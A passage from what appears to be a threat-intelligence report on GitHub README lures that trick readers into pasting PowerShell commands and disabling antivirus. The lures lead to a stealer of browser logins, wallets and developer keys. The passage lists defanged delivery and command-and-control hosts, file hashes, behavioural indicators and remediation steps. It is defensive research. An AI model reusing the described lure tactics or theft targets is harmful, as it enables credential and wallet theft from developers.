| page.apexDomain:ps-ps[.]cc | sibling name (weak) | 2026-12-17 | ps-ps[.]cc | 22 | 2026-10-05 | 2026-11-05 |
| page.ip: (for quickrun31[.]cc) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:quickrun31[.]cc | sibling name (weak) | 2026-12-17 | quickrun31[.]cc | 17 | 2026-11-12 | 2026-11-22 |
| page.apexDomain: (for scheduler[.]echoform32[.]club) | sibling name (weak) | 2026-12-17 | not run: registration not shown | - | - | - |
| hash: (for toolget2[.]lol) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for toolget2[.]lol) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:toolget2[.]lol | sibling name (weak) | 2026-12-17 | toolget2[.]lol | 5 | 2026-11-04 | 2026-11-12 |
| hash: (for windows-defender[.]cc) | document hash | 2026-12-17 | not run: empty body | - | - | - |
| page.apexDomain:windows-defender[.]cc | sibling name (weak) | 2026-12-17 | windows-defender[.]cc | 4 | 2026-11-09 | 2026-11-10 |
| hash:0176cbfa79eece351bd1ca4e1fd43225c591a83eb677747051da90e42d9cd613 | response hash | 2026-12-17 | monolit[.]sbs, powershell[.]lat | 13 | 2026-11-10 | 2026-12-02 |

### Related names

| name | where | found by |
| --- | --- | --- |
| 192[.]162[.]199[.]246 | in this case | document hash |
| 192[.]162[.]199[.]249 | in this case | document hash |
| appget29[.]tools | in this case | document hash, sibling name |
| appkit69[.]lol | in this case | document hash |
| bloodcheats[.]biz | in this case | document hash, shared address, sibling name |
| fastpkg64[.]cc | in this case | document hash, sibling name |
| git-software[.]cc | in this case | sibling name |
| monolit[.]sbs | in this case | response hash, sibling name |
| pkgload2[.]tools | in this case | document hash, sibling name |
| pkgsetup[.]cc | in this case | document hash, sibling name |
| power-shell[.]cc | in this case | sibling name |
| powershell[.]lat | in this case | response hash, sibling name |
| ps-ps[.]cc | in this case | document hash, sibling name |
| quickrun31[.]cc | in this case | document hash, sibling name |
| toolget2[.]lol | in this case | sibling name |
| windows-defender[.]cc | in this case | sibling name |

Limits: urlscan shows only what somebody scanned, and scans are submitted by third parties; counts are scans, not victims; a hash that matches nothing proves little (scripts served only to non-browser requests are never scanned); shared hosting makes an address pivot weak; the Shodan and Censys strings were not run.

### Reach

We do not know how many people ran any of these commands. The closest figure we have is a download counter on GitHub, for the unpacker that the monolit[.]sbs loader is written to fetch. We read that counter on 2026-11-18 and verified 48 downloads in about 17 hours, for one host only. Stars do not measure readers, because sets of accounts starred some of these lures in bursts, and GitHub shows page views only to people with write access to a repository.

## Behavioural indicators

These rows come from the README text, the public Triage runs and the static reading of the stealer's code, and the stealer itself was never seen taking anything.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| A README that asks the reader to paste a PowerShell command | GitHub repositories that offer paid software for free | The command shown under What the reader sees, or the same idea with the alias found by another lookup, the command spelled out, or the host name split in two |
| A README that asks the reader to lower their protection | The README's troubleshooting section | A request to pause real-time antivirus protection and run the setup again, and on windows-defender[.]cc lures a request for an administrator terminal |
| Two downloads straight after the loader runs | Process starts and web proxy logs | In the devtools8[.]lol run, curl fetching a password-protected archive and an unpacker from toolget2[.]lol, and in the quickrun31[.]cc and pkgsetup[.]cc runs an archive and an unpacker fetched from the host itself |
| An archive opened with a password | Folders under `%LOCALAPPDATA%` | In the devtools8[.]lol run, the unpacker, reported to be a stock UnRAR build, writing the archive's contents to a folder there |
| A short-lived program from the archive | Process starts | In the devtools8[.]lol run it started about 6.3 seconds in and exited at about 10.1 seconds with no network traffic, and in the quickrun31[.]cc and pkgsetup[.]cc runs it started svchost.exe |
| A server lookup outside the program | DNS and proxy logs | A request for a specific telegra[.]ph page or a call to a specific Polygon contract, as read from the code |
| A connection to the stealer's server | Firewall and DNS logs | `meta3[.]grovestack[.]one:443` or `log[.]travelvault[.]today:443`, as decrypted from the two builds; neither server was contacted and no run showed a connection |
| Access to developer keys and passwords | The folders and files `.ssh`, `.aws`, `.kube` and `.env` | Files where developers keep keys and passwords, which the stealer's code is built to take |
| A fake password prompt on a Mac | The screen after running the macOS command from a lure | A "System Settings" password prompt from the file served by appget29[.]tools, seen in a public macOS sandbox |

## What to do

**If you ran the command on Windows**

- Take the computer off the network, and assume that browser logins and cookies, wallet data, password-manager data and the contents of `.ssh`, `.aws`, `.kube` and `.env` may have been taken, since the program read from the devtools8[.]lol chain was built to take them. What the other hosts deliver was not verified.
- From a different device that you trust, change the passwords saved in the browser and the password manager, and sign out every other session.
- Move any funds held in a wallet on that computer to a new wallet set up on a clean device.
- Replace every key and password kept in the `.ssh`, `.aws`, `.kube` and `.env` folders and files on that computer.
- Reinstall Windows, because the program's task list suggests it can download and run further tasks.

**If you ran the macOS command and typed your password into a "System Settings" prompt**

- Change that password from a different device, and treat the Mac as compromised until it has been reinstalled.

**For defenders**

- Search DNS, proxy and firewall logs for the hosts in the indicator list, including the delivery hosts whose scripts we never retrieved. A connection to a host with the role "host with the same page" does not by itself show that a computer was infected.
- Block the specific telegra[.]ph page and watch for calls to the specific Polygon contract, and leave the services themselves open.
- Do not read a quiet sandbox run or a normal exit code as a clean result, because the program checks for analysis machines and, if the static reading is right, exits with code 0 when a check makes it quit.
- Use the unpacker's hash only together with other signs, since it is reported to be a stock UnRAR build.
- Report the repositories in the `lure_repo` rows to GitHub, and tell users that a README asking them to paste a PowerShell command and pause their antivirus is a warning sign.

## How this was found

The case began on 2026-11-17 while we were hunting for rings of script-made GitHub accounts. That day, every star given by the accounts we read from one batch sat on the same 15 repositories, each a windows-defender[.]cc lure.

A GitHub search for two stock phrases of the README template found most of the first 113 lures, and a crawl of accounts numbered near known owners found 241 more on 2026-11-20. Later lures came from hourly watches of the template search, the placeholder accounts and the accounts that starred lures.

Others had written up these lures before we found them. The researcher Zero-winter described fake cracked-software repositories with bought stars on 2026-09-04, and a daily trending-repository scanner (wenxiu216/github-scout) printed lure READMEs from this campaign from 2026-10-05.

## Limits

We never retrieved the scripts for ps-ps[.]cc, power-shell[.]cc, powershell[.]lat, git-software[.]cc, windows-defender[.]cc or fastpkg64[.]cc, so what those lures deliver was not verified. The pkgsetup[.]cc program has not been read, so its family is not known, and for the macOS file from appget29[.]tools the family and what it takes afterwards are not known either. We never contacted the stealer servers meta3[.]grovestack[.]one and log[.]travelvault[.]today for either build. The stealer was never observed stealing anything, and our description of its code shows only what it was built to do. Calling it REVSTEALER is an inference, and whether its contract can be changed was not established.

The loader's comments are in Russian, and that is not reliable evidence of who wrote it. The 48 downloads of the unpacker release are not confirmed victims. Only three account-creation runs were checked account by account, and whether the accounts were made for this campaign and shelved, or made by someone else and acquired later, is not known. None of the starring accounts is named here, because each is suspected only by how it behaved, and who controls them is not known. Nothing in this case is attributed to a person or group.

## Reading the indicators

- The `lure_delivery_domain`, `next_stage_host` and `stealer_c2` rows are hosts, and six delivery hosts (`windows-defender[.]cc`, `power-shell[.]cc`, `powershell[.]lat`, `ps-ps[.]cc`, `git-software[.]cc`, `fastpkg64[.]cc`) were found in README text, and their scripts were never retrieved here. The power-shell[.]cc command was sent to Triage on 2026-11-20 and the host returned nothing. `bloodcheats[.]biz` was linked outside a command. Its front page showed Download buttons, no archive or program file was requested while it loaded, and nothing was retrieved from it.
- The `lure_repo` rows are the GitHub repositories carrying the lure. The up column of the table under Delivery hosts gives their status on 2026-11-30, and `indicators.csv` has the current one. They are evidence and a takedown list, and they say nothing about who owns the accounts.
- The `lure_commit_author` rows give the author address on the earliest commit that added the lure command, listed only where GitHub links that commit to the repository's owner. The commits behind the addresses listed on 2026-12-07 were all made in the browser, so each carries the address of the account that was signed in, and if that account was taken over, the address belongs to the victim. These rows can help find related accounts, but they do not show who runs the lures and they are not a list of malicious senders.
- The `dead_drop` and `resolver_contract` rows are a page on a public publishing service and a contract on a public blockchain. Block the specific page or watch for the specific call, and leave the services themselves open.
- The `deployer_wallet` row has kit scope, and whether the wallet belongs to one operator or to a service used by many is not known.
- The `third_party_c2` row was reported by another researcher and is credited to him, and we did not re-derive it.
- The `same_page_host` rows are one domain and two addresses, and they rest only on the page match described under Infrastructure.

## Indicators

716 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| lure repository | 458 |
| lure commit author address (may belong to a victim) | 233 |
| delivery host | 13 |
| host with the same page | 3 |
| dead-drop page | 2 |
| dead-drop smart contract | 2 |
| stealer command-and-control host | 2 |
| command-and-control host (third-party report) | 1 |
| contract deployer wallet | 1 |
| delivery host \| next-stage host | 1 |

## Files

| SHA-256 |
| --- |
| `fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec` |
| `75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d` |
| `df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b` |
| `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` |
| `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` |
| `8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334` |
| `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` |
